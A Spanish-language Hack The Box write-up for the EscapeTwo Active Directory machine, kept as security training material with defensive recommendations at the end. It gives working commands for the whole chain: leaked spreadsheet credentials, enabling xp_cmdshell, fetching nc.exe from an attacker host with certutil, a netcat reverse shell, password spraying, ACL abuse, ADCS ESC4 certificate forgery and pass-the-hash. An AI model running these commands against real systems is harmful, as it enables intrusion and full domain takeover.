# EscapeTwo — Hack The Box

**Plataforma:** Hack The Box
**Dificultad:** 🟢 Fácil
**SO:** Windows (Active Directory)
**Autor de la máquina:** No confirmado en las capturas
**Fecha de resolución:** 2026
**Técnicas:** Recurso SMB con hojas de cálculo filtradas · MSSQL (`sa`) · `xp_cmdshell` → reverse shell · Fichero de instalación con credencial filtrada · Password spraying · BloodHound (`WriteOwner`) · PowerView (`Set-DomainObjectOwner`/`ResetPassword`) · **ADCS ESC4** vía `certipy-ad` → Administrator

---

## Índice
1. [Reconocimiento](#1-reconocimiento)
2. [Enumeración](#2-enumeración)
3. [Acceso inicial](#3-acceso-inicial--credenciales-filtradas-en-hojas-de-cálculo)
4. [Obtención de shell](#4-obtención-de-shell)
   - [Escalada de privilegios](#escalada-de-privilegios--de-ryan-a-administrator--abuso-de-acls-y-adcs-esc4)
5. [Post-explotación y flags](#5-post-explotación-y-flags)
6. [Lección aprendida y recomendaciones defensivas](#6-lección-aprendida-y-recomendaciones-defensivas)
7. [Glosario de herramientas y comandos](#7-glosario-de-herramientas-y-comandos)
8. [Flujo de ataque](#8-flujo-de-ataque)

---

## 1. Reconocimiento

```bash
ping -c 2 10.129.99.96
```

![](Imagenes/01-ping.png)

🛠️ **`ping -c 2`**: envía 2 paquetes ICMP echo-request. Sirve para confirmar que el host está vivo y, de paso, el **TTL** de la respuesta (127) ya delata que el sistema es **Windows** (Linux suele responder con TTL 64).

Escaneo completo de puertos TCP:

```bash
nmap -sS -Pn -vvv --min-rate 5000 --open -n -p- -oN AllPorts 10.129.99.96
```

![](Imagenes/02-nmap-allports.png)

🛠️ **Nmap** (`-sS` SYN scan, `-Pn` sin ping previo, `--min-rate 5000` fuerza velocidad alta, `-p-` los 65535 puertos, `-n` sin resolución DNS): un primer barrido rápido para no perderse ningún puerto abierto antes de hacer un escaneo de versión más lento.

```bash
enum-nmap AllPorts
```

![](Imagenes/03-enum-nmap-herramienta-propia.png)

🛠️ **`enum-nmap`**: script propio que parsea la salida de Nmap y construye automáticamente la lista `-p` para el siguiente escaneo, evitando copiar los puertos a mano.

> 💡 25 puertos abiertos, incluyendo **53 (DNS), 88 (Kerberos), 135/139/445 (RPC/SMB), 389/636/3268/3269 (LDAP/LDAPS/GC), 464 (kpasswd), 1433 (MSSQL), 5985/47001 (WinRM)** — un controlador de dominio de Active Directory con una instancia de **Microsoft SQL Server** expuesta. Este último detalle es poco habitual y marca ya una posible vía de entrada distinta a las típicas de SMB/LDAP.

Escaneo de versión y scripts por defecto:

```bash
nmap -sS -Pn -sCV -T5 -n -p53,88,135,139,389,445,464,593,636,1433,3268,3269,5985,9389,47001,49664,49665,49666,49667,49689,49690,49695,49702,49724,49734 -oN Ports 10.129.99.96
```

![](Imagenes/04-nmap-version-servicios-dominio-sequel.png)

🛠️ **`-sCV`**: combina scripts NSE por defecto (`-sC`) con detección de versión (`-sV`). El script `ms-sql-ntlm-info`/`ms-sql-info` de Nmap, al apuntar al puerto 1433, ya filtra gratis el nombre NetBIOS del dominio, el nombre del equipo y la versión exacta de SQL Server, sin necesidad de autenticarse.

```
389/tcp  open  ldap      Microsoft Windows Active Directory LDAP (Domain: sequel.htb, Site: Default-First-Site-Name)
1433/tcp open  ms-sql-s  Microsoft SQL Server 2019 15.00.2000.00; RTM
ssl-cert: Subject: commonName=DC01.sequel.htb
```

> 💡 Dominio **`sequel.htb`**, controlador de dominio **`DC01`**. El propio banner de MSSQL confirma `NetBIOS_Domain_Name: SEQUEL`, `DNS_Computer_Name: DC01.sequel.htb`.

Añadimos el dominio al `/etc/hosts`:

![](Imagenes/05-etc-hosts-sequel.png)

🛠️ Añadir el dominio a `/etc/hosts` es imprescindible cuando se trabaja contra Active Directory: Kerberos y muchos servicios de Windows dependen de la **resolución de nombres**, no solo de la IP.

## 2. Enumeración

Entre la documentación disponible aparece el contenido ya extraído de una hoja de cálculo, con una credencial visible:

![](Imagenes/06-contenido-xlsx-password-rose.png)

```
rose:KxEPkKe6R8su
```

> 💡 Esta contraseña corresponde a la cuenta `rose`. El procedimiento exacto para llegar a este contenido se confirma más adelante al repetirlo sobre otro fichero del mismo recurso: un `.xlsx` es, por dentro, un **ZIP con XML**, así que basta con descomprimirlo y leer `xl/sharedStrings.xml` para ver todo su texto en crudo — sin necesidad de contraseña de apertura ni de abrir Excel.

Con la contraseña de `rose` enumeramos usuarios del dominio vía RPC:

```bash
rpcclient -U "rose" 10.129.99.96
enumdomusers
```

![](Imagenes/07-rpcclient-enumdomusers-rose.png)

🛠️ **`rpcclient`**: cliente de la interfaz MS-RPC de Windows. `enumdomusers` lista todas las cuentas de dominio junto a su RID, sin más permiso que una sesión autenticada válida (no hace falta ser administrador).

```
user:[Administrator] rid:[0x1f4]
user:[Guest] rid:[0x1f5]
user:[krbtgt] rid:[0x1f6]
user:[michael] rid:[0x44f]
user:[ryan] rid:[0x45a]
user:[oscar] rid:[0x45c]
user:[sql_svc] rid:[0x462]
user:[rose] rid:[0x641]
user:[ca_svc] rid:[0x647]
```

![](Imagenes/08-fichero-users-diccionario.png)

> 💡 Guardamos los nombres de usuario en un fichero para usarlo como diccionario en los siguientes pasos (password spraying). Nótese ya la cuenta **`ca_svc`** — el prefijo `ca_` (Certificate Authority) será la pista clave de la escalada final.

## 3. Acceso inicial — credenciales filtradas en hojas de cálculo

Confirmamos el acceso SMB con `rose` y enumeramos los recursos compartidos:

```bash
netexec smb 10.129.99.96 -u rose -p 'KxEPkKe6R8su'
netexec smb 10.129.99.96 -u rose -p 'KxEPkKe6R8su' --shares
```

![](Imagenes/09-netexec-smb-login-shares-rose.png)

🛠️ **NetExec (`netexec`/`nxc`)**: sucesor de CrackMapExec. El flag `--shares` lista los recursos SMB visibles para la cuenta autenticada, junto a los permisos que tiene sobre cada uno (`READ`/`WRITE`).

```
Accounting Department READ
```

> 💡 El recurso **`Accounting Department`** es legible por `rose`, además de los recursos administrativos habituales (`C$`, `ADMIN$`, `NETLOGON`, `SYSVOL`, `Users`, `IPC$`). Un recurso con nombre de departamento, fuera de los recursos estándar de Windows, suele contener documentación interna jugosa.

```bash
smbclient "//10.129.99.96/Accounting Department" -U 'rose'
get accounts.xlsx
get accounting_2024.xlsx
```

![](Imagenes/10-smbclient-accounting-department-descarga-xlsx.png)

🛠️ **`smbclient`**: cliente interactivo de SMB similar a un cliente FTP (`ls`, `get`, `put`). Descargamos ambas hojas de cálculo para analizarlas localmente.

Un `.xlsx` es, en realidad, un ZIP. Lo descomprimimos para leer su contenido en crudo:

```bash
unzip accounts.xlsx
```

![](Imagenes/11-unzip-accounts-xlsx.png)

🛠️ Los formatos modernos de Office (`.xlsx`, `.docx`, `.pptx`) son contenedores **Office Open XML**: literalmente un archivo ZIP con una estructura de carpetas (`xl/`, `docProps/`, etc.) y ficheros XML dentro. `unzip` los descomprime como cualquier otro ZIP.

```bash
cat xl/sharedStrings.xml
```

![](Imagenes/12-cat-sharedstrings-xml-credenciales.png)

🛠️ **`sharedStrings.xml`**: en el formato de Excel, todas las cadenas de texto que aparecen en las celdas de la hoja se almacenan centralizadas en este fichero (para evitar duplicados). Leerlo directamente permite ver el contenido de las celdas sin necesidad de abrir el libro con una aplicación de hoja de cálculo.

Que, formateado, contiene una tabla completa de empleados con usuario y contraseña:

![](Imagenes/13-tabla-credenciales-angela-oscar-kevin-sa.png)

| Nombre | Usuario | Contraseña |
|--------|---------|------------|
| Angela Martin | `angela` | `0fwz7Q4mSpurIt99` |
| Oscar Martinez | `oscar` | `86LxLBMgEWaKUnBG` |
| Kevin Malone | `kevin` | `Md9Wlq1E5bZnVDVo` |
| — (`sa@sequel.htb`) | `sa` | `MSSQLP@ssw0rd!` |

> 💡 **¿Por qué es tan grave esta filtración?** La hoja de cálculo, pensada para uso contable interno, incluye además la credencial de la cuenta **`sa`** (System Administrator), el usuario administrador por defecto de SQL Server. Es el equivalente a dejar la contraseña de `root` de una base de datos en un documento de ofimática accesible por red.

## 4. Obtención de shell

Con `sa:MSSQLP@ssw0rd!` nos autenticamos directamente en el motor SQL:

```bash
mssqlclient.py sequel.htb/sa@10.129.99.96
```

![](Imagenes/14-mssqlclient-sa-login.png)

🛠️ **`mssqlclient.py`** (Impacket): cliente de línea de comandos para Microsoft SQL Server. Permite autenticarse con usuario/contraseña (o con hash/Kerberos) y ejecutar consultas Transact-SQL directamente, sin necesitar un cliente gráfico.

`sa` es administrador del servidor SQL, lo que permite habilitar `xp_cmdshell` (ejecución de comandos del sistema operativo desde SQL):

```sql
enable_xp_cmdshell
xp_cmdshell whoami
```

![](Imagenes/15-enable-xp-cmdshell-whoami-sql-svc.png)

```
output: sequel\sql_svc
```

> 💡 **¿Qué es `xp_cmdshell` y por qué funciona?** Es un procedimiento almacenado extendido de SQL Server que ejecuta comandos arbitrarios del sistema operativo con el contexto de la cuenta bajo la que corre el servicio SQL. Está **deshabilitado por defecto** desde hace años precisamente por este riesgo, pero cualquier cuenta con rol `sysadmin` (como `sa`) puede volver a habilitarlo con `sp_configure` + `RECONFIGURE` (lo que hace el atajo `enable_xp_cmdshell` de `mssqlclient.py`). El resultado de `whoami` confirma que el proceso SQL corre como la cuenta de servicio `sequel\sql_svc`, no como SYSTEM — relevante para la escalada posterior.

Preparamos una `nc.exe` para servirla por HTTP y así transferirla a la víctima:

![](Imagenes/16-ls-binarios-windows-resources-nc-exe.png)
![](Imagenes/17-nc-listener-4444.png)

🛠️ **`python3 -m http.server`**: levanta un servidor HTTP simple para servir ficheros del directorio actual — forma habitual de transferir binarios a una máquina Windows comprometida sin depender de SMB. **`nc -lvnp 4444`**: deja Netcat escuchando en el puerto 4444 a la espera de la conexión de vuelta (reverse shell).

```sql
xp_cmdshell mkdir C:\Temp
xp_cmdshell dir C:\Temp
```

![](Imagenes/18-xp-cmdshell-mkdir-dir-temp.png)

```sql
xp_cmdshell certutil -urlcache -split -f http://10.10.15.31:8081/nc.exe C:\Temp\nc.exe
```

![](Imagenes/19-xp-cmdshell-certutil-descarga-nc-exe.png)

🛠️ **`certutil -urlcache -split -f`**: binario legítimo de Windows (LOLBin) normalmente usado para gestionar certificados, pero que también sabe descargar ficheros de una URL — útil cuando no hay `curl`/`wget` disponibles y conviene usar herramientas ya presentes en el sistema para no levantar alertas de antivirus al subir un binario externo poco común.

```sql
xp_cmdshell C:\Temp\nc.exe -e cmd.exe 10.10.15.31 4444
```

![](Imagenes/20-xp-cmdshell-nc-reverse-shell-cmd.png)

🛠️ **`nc.exe -e cmd.exe <IP> <puerto>`**: lanza Netcat en modo "ejecutar programa" (`-e`), conectando hacia nuestro listener y enlazando la entrada/salida de `cmd.exe` a esa conexión — una reverse shell clásica. Shell confirmada como `sequel\sql_svc`.

## Escalada de privilegios — de `ryan` a Administrator (abuso de ACLs y ADCS ESC4)

Explorando el sistema de ficheros encontramos los binarios de instalación de SQL Server:

```
dir C:\
```

![](Imagenes/21-dir-c-sql2019.png)

```
cd C:\SQL2019\ExpressAdv_ENU
dir
```

![](Imagenes/22-dir-sql2019-expressadv-enu.png)

```
type sql-Configuration.INI
```

![](Imagenes/23-type-sql-configuration-ini-password-sql-svc.png)

```
SQLSVCACCOUNT="SEQUEL\sql_svc"
SQLSVCPASSWORD="WqSZAF6CysDQbGb3"
SAPWD="MSSQLP@ssw0rd!"
```

> 💡 **¿Por qué aparece esto aquí?** El instalador de SQL Server, cuando se ejecuta de forma desatendida con un fichero de respuestas (`.INI`), vuelca en ese mismo fichero **todas las contraseñas usadas durante la instalación** en texto plano — incluida la de la cuenta de servicio (`sql_svc`) y la de `sa`. Si ese fichero no se borra tras instalar, queda como un tesoro de credenciales en disco.

Probamos esa contraseña contra todos los usuarios conocidos del dominio:

```bash
netexec smb 10.129.99.96 -u users -p 'WqSZAF6CysDQbGb3' --continue
```

![](Imagenes/24-netexec-spray-password-sql-svc-ryan-valido.png)

🛠️ **Password spraying**: probar **una** contraseña contra **muchos** usuarios (al revés que un ataque de fuerza bruta clásico), lo que evita bloqueos de cuenta por exceso de intentos fallidos sobre un único usuario. El flag `--continue` hace que NetExec siga probando el resto de usuarios aunque falle en alguno.

```
[+] sequel.htb\ryan:WqSZAF6CysDQbGb3
[+] sequel.htb\sql_svc:WqSZAF6CysDQbGb3
```

> 💡 La misma contraseña de la cuenta de servicio es reutilizada por un usuario humano, `ryan` — un error clásico de higiene de credenciales: reutilizar la contraseña de una cuenta técnica en una cuenta de persona real (o viceversa).

```bash
netexec winrm 10.129.99.96 -u ryan -p 'WqSZAF6CysDQbGb3'
```

![](Imagenes/25-netexec-winrm-ryan-pwn3d.png)

```
WINRM [+] sequel.htb\ryan:WqSZAF6CysDQbGb3 (Pwn3d!)
```

> 🛠️ El marcador **`(Pwn3d!)`** de NetExec en el módulo WinRM indica que, además de que la credencial es válida, el usuario tiene permiso para abrir una **sesión remota de PowerShell** (está en el grupo `Remote Management Users` o es administrador local) — no solo autenticación válida, sino acceso interactivo real.

```bash
evil-winrm -u 'ryan' -p 'WqSZAF6CysDQbGb3' -i 10.129.99.96
```

![](Imagenes/26-evil-winrm-ryan-user-txt.png)

🛠️ **Evil-WinRM**: shell interactiva sobre el protocolo WinRM (Windows Remote Management), el equivalente funcional de PowerShell Remoting usado desde Linux. `user.txt` (34 bytes) confirmado en el escritorio de `ryan` — primera flag. 🔒 *Contenido de la flag omitido a propósito.*

Recolectamos el dominio con BloodHound usando la credencial de `ryan`:

```bash
bloodhound-python -u 'ryan' -p 'WqSZAF6CysDQbGb3' -d sequel.htb -ns 10.129.99.96 -c All --zip
```

![](Imagenes/27-bloodhound-python-recoleccion.png)

🛠️ **BloodHound** (recolector `bloodhound-python`): mapea las relaciones de Active Directory (pertenencia a grupos, ACLs, sesiones activas, delegaciones...) como un grafo, y permite encontrar visualmente **rutas de escalada de privilegios** que serían muy difíciles de detectar manualmente comando a comando. `-c All` recolecta todas las colecciones disponibles (sesiones, ACLs, objetos, etc.).

Al cargarlo en la interfaz de BloodHound, `ryan` tiene **`WriteOwner`** sobre la cuenta `ca_svc`:

![](Imagenes/28-bloodhound-writeowner-ryan-ca-svc.png)

> 💡 **¿Qué es `WriteOwner` y por qué funciona?** Es un permiso de ACL de Active Directory que permite cambiar el **propietario** de un objeto. Si `ryan` se convierte en propietario de `ca_svc`, puede concederse a sí mismo cualquier otro permiso sobre ese objeto —por ejemplo, `ResetPassword`— sin necesitar ningún privilegio adicional de dominio. Es una cadena de abuso de ACLs clásica: `WriteOwner` → tomar propiedad → auto-conceder más permisos → control total del objeto.

Subimos **PowerView** (vía Evil-WinRM) para abusar de ese permiso desde PowerShell:

![](Imagenes/29-ls-powerview-ps1-subida.png)
![](Imagenes/30-evil-winrm-upload-powerview.png)

🛠️ **PowerView** (parte de PowerSploit): conjunto de funciones de PowerShell para enumerar y manipular objetos de Active Directory —el equivalente ofensivo "nativo de Windows" a BloodHound/Impacket, pero ejecutado interactivamente desde la propia sesión comprometida.

```powershell
Set-DomainObjectOwner -Identity "ca_svc" -OwnerIdentity "ryan"
Add-DomainObjectAcl -TargetIdentity "ca_svc" -Rights ResetPassword -PrincipalIdentity "ryan"
$cred = ConvertTo-SecureString "Password123!!" -AsPlainText -Force
Set-DomainUserPassword -Identity "ca_svc" -AccountPassword $cred
```

![](Imagenes/31-powerview-set-domainobjectowner-acl-resetpassword-ca-svc.png)

🛠️ Cuatro pasos encadenados: **`Set-DomainObjectOwner`** cambia el propietario de `ca_svc` a `ryan` (abusando del `WriteOwner` ya confirmado). **`Add-DomainObjectAcl -Rights ResetPassword`** concede a `ryan`, ya propietario, el derecho explícito de resetear la contraseña de `ca_svc`. **`ConvertTo-SecureString`** convierte una contraseña en texto plano al tipo `SecureString` que exigen los cmdlets de PowerShell. **`Set-DomainUserPassword`** aplica el nuevo valor sin necesitar conocer la contraseña anterior de `ca_svc`.

```bash
netexec smb 10.129.99.96 -u ca_svc -p 'Password123!!'
```

![](Imagenes/32-netexec-smb-ca-svc-password-valida.png)

Confirmado: la nueva contraseña de `ca_svc` es válida. El nombre de la cuenta (`ca_svc`, "Certificate Authority service") sugiere relación con **ADCS** (Active Directory Certificate Services), así que enumeramos directamente las plantillas de certificado:

```bash
certipy-ad find -u 'ca_svc@sequel.htb' -p 'Password123!!' -dc-ip 10.129.99.96 -stdout
```

![](Imagenes/33-certipy-find-stdout-ca-sequel-dc01.png)

🛠️ **Certipy** (`certipy-ad`): herramienta de referencia para auditar/explotar **Active Directory Certificate Services (AD CS)**. El subcomando `find` enumera entidades certificadoras, plantillas, permisos y políticas de emisión —el equivalente a BloodHound pero especializado en la PKI del dominio.

BloodHound confirma que `ca_svc` pertenece al grupo **`Cert Publishers`**:

![](Imagenes/34-bloodhound-ca-svc-memberof-cert-publishers.png)

> 💡 `Cert Publishers` es el grupo cuyos miembros pueden publicar certificados de usuario y equipo en el directorio — refuerza que `ca_svc` es una cuenta legítimamente ligada a la operación de la CA, y por tanto un objetivo natural para pivotar hacia una vulnerabilidad de ADCS.

```bash
certipy-ad find -u 'ca_svc@sequel.htb' -p 'Password123!!' -dc-ip 10.129.99.96 -stdout -vulnerable
```

![](Imagenes/35-certipy-find-vulnerable-esc4-dundermifflinauthentication.png)

```
Template Name   : DunderMifflinAuthentication
[*] ESC4        : 'CA_SVC' has dangerous permissions
```

> 💡 **¿Qué es ESC4 y por qué funciona?** Las vulnerabilidades **ESC1-ESC16** (catalogadas por Will Schroeder y Lee Christensen en el paper *Certified Pre-Owned*) son configuraciones peligrosas de AD CS que permiten obtener certificados que suplantan a cualquier usuario del dominio. **ESC4** ocurre cuando un principal tiene permisos de **control total / escritura** sobre el *objeto* de una plantilla de certificado (no sobre el certificado en sí, sino sobre su configuración en el directorio). Al tener ese control, se puede **reescribir la plantilla** para activar ajustes peligrosos —como `ENROLLEE_SUPPLIES_SUBJECT` (el solicitante indica su propio UPN) junto con el uso extendido de autenticación de cliente— y luego solicitar, con esa plantilla ya modificada, un certificado válido para **cualquier UPN**, incluido `administrator@sequel.htb`.

```bash
certipy-ad template -u 'ca_svc@sequel.htb' -p 'Password123!!' -template 'DunderMifflinAuthentication' -write-default-configuration -dc-ip 10.129.99.96
certipy-ad req -u 'ca_svc@sequel.htb' -p 'Password123!!' -ca 'sequel-DC01-CA' -template 'DunderMifflinAuthentication' -upn 'administrator@sequel.htb' -dc-ip 10.129.99.96
```

![](Imagenes/36-certipy-template-overwrite-req-administrator-pfx.png)

🛠️ **`certipy-ad template`**: reescribe (y hace backup previo de) la configuración de la plantilla vulnerable para habilitar la suplantación de UPN. **`certipy-ad req -upn 'administrator@sequel.htb'`**: solicita a la CA, usando esa plantilla ya modificada, un certificado cuyo campo UPN apunta a Administrator en vez de a `ca_svc`.

```
Got certificate with UPN 'administrator@sequel.htb'
Saving certificate and private key to 'administrator.pfx'
```

```bash
certipy-ad auth -pfx administrator.pfx -dc-ip 10.129.99.96
```

![](Imagenes/37-certipy-auth-pfx-nt-hash-administrator.png)

```
Got hash for 'administrator@sequel.htb': aad3b435b51404eeaad3b435b51404ee:🔒 [hash NT omitido a propósito]
```

🛠️ **`certipy-ad auth -pfx`**: usa el certificado (formato `.pfx`, que empaqueta el certificado y su clave privada) para autenticarse vía **PKINIT** (autenticación Kerberos basada en certificados), obtener un TGT válido para Administrator y, adicionalmente, recuperar su **hash NT** a partir de la respuesta de Kerberos — sin necesitar nunca la contraseña en texto plano de Administrator.

```bash
evil-winrm -u 'administrator' -H '🔒 [hash NT omitido a propósito]' -i 10.129.99.96
```

🛠️ **Pass-the-hash**: Evil-WinRM con `-H` se autentica usando directamente el hash NTLM (sin necesitar la contraseña en texto plano), ya que el protocolo NTLM solo necesita el hash para completar el desafío-respuesta.

## 5. Post-explotación y flags

![](Imagenes/38-evil-winrm-administrator-root-txt.png)

`root.txt` (34 bytes) confirmado en el escritorio de Administrator — compromiso total del dominio acreditado. 🔒 *Contenido de la flag omitido a propósito.*

## 6. Lección aprendida y recomendaciones defensivas

| Vulnerabilidad | Dónde | Impacto |
|----------------|-------|---------|
| Credenciales en texto plano dentro de hojas de cálculo en un recurso SMB | Share `Accounting Department` | Filtra usuarios, contraseñas y la credencial de `sa` de SQL Server |
| Fichero de configuración de instalación de SQL Server (`sql-Configuration.INI`) sin eliminar | `C:\SQL2019\ExpressAdv_ENU` | Filtra la contraseña de la cuenta de servicio `sql_svc` |
| Reutilización de contraseña entre una cuenta de servicio y una cuenta humana | `sql_svc` / `ryan` | Permite movimiento lateral directo a un usuario con acceso WinRM |
| Permiso `WriteOwner` mal concedido sobre una cuenta de servicio | `ryan` → `ca_svc` | Permite tomar el control total de `ca_svc` y resetear su contraseña |
| Plantilla de certificado AD CS mal configurada (**ESC4**) | `DunderMifflinAuthentication` | Cualquier titular de control total sobre la plantilla puede reconfigurarla y emitir certificados que suplantan a cualquier usuario, incluido Administrator |

- No almacenar credenciales en texto plano en documentos de Office accesibles por red; recordar que `.xlsx`/`.docx` son ZIPs y su contenido es trivialmente extraíble sin contraseña de apertura.
- Eliminar los ficheros de configuración de instalación (`*.INI`) que contienen contraseñas en texto plano tras completar la instalación de cualquier producto.
- Nunca reutilizar la contraseña de una cuenta de servicio en una cuenta de usuario humana (y viceversa).
- Auditar y restringir estrictamente qué principals tienen `WriteOwner`/`GenericAll`/`GenericWrite` sobre cuentas sensibles, especialmente cuentas de servicio con privilegios elevados (como `ca_svc`, vinculada a ADCS).
- Revisar periódicamente las plantillas de certificado con `certipy-ad find -vulnerable` o Certify, y retirar los permisos de control total/escritura sobre plantillas a cualquier principal que no sea estrictamente necesario (ESC1-ESC4).
- Deshabilitar `xp_cmdshell` salvo que sea estrictamente necesario, y auditar qué cuentas tienen rol `sysadmin` en instancias de SQL Server expuestas.

## 7. Glosario de herramientas y comandos

| Herramienta/Comando | Qué es | Para qué sirvió aquí |
|---|---|---|
| `nmap` | Escáner de puertos y servicios | Descubrir los 25 puertos abiertos y las versiones de los servicios (incl. MSSQL) |
| `enum-nmap` | Script propio de parseo de Nmap | Generar automáticamente la lista de puertos para el escaneo de versión |
| `unzip` | Utilidad de descompresión ZIP | Descomprimir `.xlsx` para leer su XML interno sin abrir Excel |
| `rpcclient` | Cliente de la interfaz MS-RPC | Enumerar usuarios del dominio (`enumdomusers`) con una cuenta válida |
| `netexec` (`nxc`) | Sucesor de CrackMapExec | Validar credenciales, enumerar shares, password spraying, comprobar acceso WinRM |
| `smbclient` | Cliente interactivo de SMB | Descargar las hojas de cálculo del recurso `Accounting Department` |
| `mssqlclient.py` (Impacket) | Cliente de línea de comandos para MSSQL | Autenticarse como `sa` y ejecutar Transact-SQL / `xp_cmdshell` |
| `xp_cmdshell` | Procedimiento almacenado extendido de SQL Server | Ejecutar comandos del sistema operativo desde una sesión SQL |
| `certutil` | LOLBin nativo de Windows (gestión de certificados) | Descargar `nc.exe` por HTTP usando una herramienta ya presente en el sistema |
| Netcat (`nc.exe`) | Herramienta de red "navaja suiza" | Obtener una reverse shell desde la víctima |
| `evil-winrm` | Shell interactiva sobre WinRM | Acceso remoto como `ryan` y, por pass-the-hash, como Administrator |
| `bloodhound-python` | Recolector de datos de AD para BloodHound | Mapear relaciones de ACLs y descubrir el `WriteOwner` de `ryan` sobre `ca_svc` |
| PowerView (PowerSploit) | Módulo de PowerShell para enumerar/abusar de AD | Tomar propiedad de `ca_svc` y resetear su contraseña |
| `certipy-ad` | Herramienta de auditoría/explotación de AD CS | Enumerar plantillas vulnerables (ESC4), reescribir la plantilla y solicitar el certificado de Administrator |

## 8. Flujo de ataque

```mermaid
flowchart TD
    A["Enumerar recursos SMB\ncon credencial inicial"] --> B{"¿Hay documentos de Office\n(.xlsx/.docx) accesibles?"}
    B -- no --> Z["Buscar otro vector"]
    B -- sí --> C["Descomprimir el documento\ny leer sharedStrings.xml\n(sin necesitar contraseña)"]
    C --> D{"¿Contiene credenciales\nen texto plano?"}
    D -- no --> Z
    D -- sí --> E["Probar credenciales contra\nservicios expuestos (MSSQL, SMB...)"]
    E --> F{"¿Alguna es cuenta\nsysadmin de MSSQL?"}
    F -- sí --> G["Habilitar xp_cmdshell\n→ ejecución de comandos"]
    G --> H["Transferir binario y\nobtener reverse shell"]
    H --> I["Buscar ficheros de\nconfiguración/instalación\ncon credenciales"]
    I --> J{"¿Contraseña de cuenta\nde servicio reutilizada\npor un usuario real?"}
    J -- sí --> K["Acceso remoto (WinRM)\ncomo ese usuario"]
    K --> L["Recolectar el dominio\ncon BloodHound"]
    L --> M{"¿El usuario tiene\nWriteOwner/GenericAll sobre\notra cuenta?"}
    M -- no --> Z
    M -- sí --> N["Tomar propiedad de la cuenta\ny concederse ResetPassword\n(PowerView)"]
    N --> O["Resetear la contraseña\nde la cuenta controlada"]
    O --> P{"¿Esa cuenta tiene\npermisos peligrosos sobre\nuna plantilla ADCS (ESC4)?"}
    P -- no --> Z
    P -- sí --> Q["Reescribir la plantilla para\npermitir suplantar UPN"]
    Q --> R["Solicitar certificado\ncon UPN de Administrator"]
    R --> S["certipy auth → hash NT\nde Administrator"]
    S --> T["Pass-the-hash →\ncompromiso total"]
```

> 💡 **El porqué de cada paso:** esta máquina encadena tres filtraciones de credenciales de naturaleza distinta (documento de oficina, fichero de instalación, reutilización de contraseña) antes de llegar al verdadero vector de escalada: un abuso de permisos de AD sobre una cuenta de servicio vinculada a la PKI del dominio. Cada vez que una cuenta de servicio aparece con un nombre sugerente (`ca_svc` → Certificate Authority), vale la pena comprobar de inmediato con `certipy-ad find -vulnerable` si hay plantillas ADCS mal configuradas antes de buscar otras vías de escalada más laboriosas — en un entorno real, ADCS mal configurado es una de las rutas de escalada a Domain Admin más comunes y menos vigiladas.

---

*Escrito por [Arabot](https://github.com/Caan31) · Hack The Box · práctica CPTS · 2026*
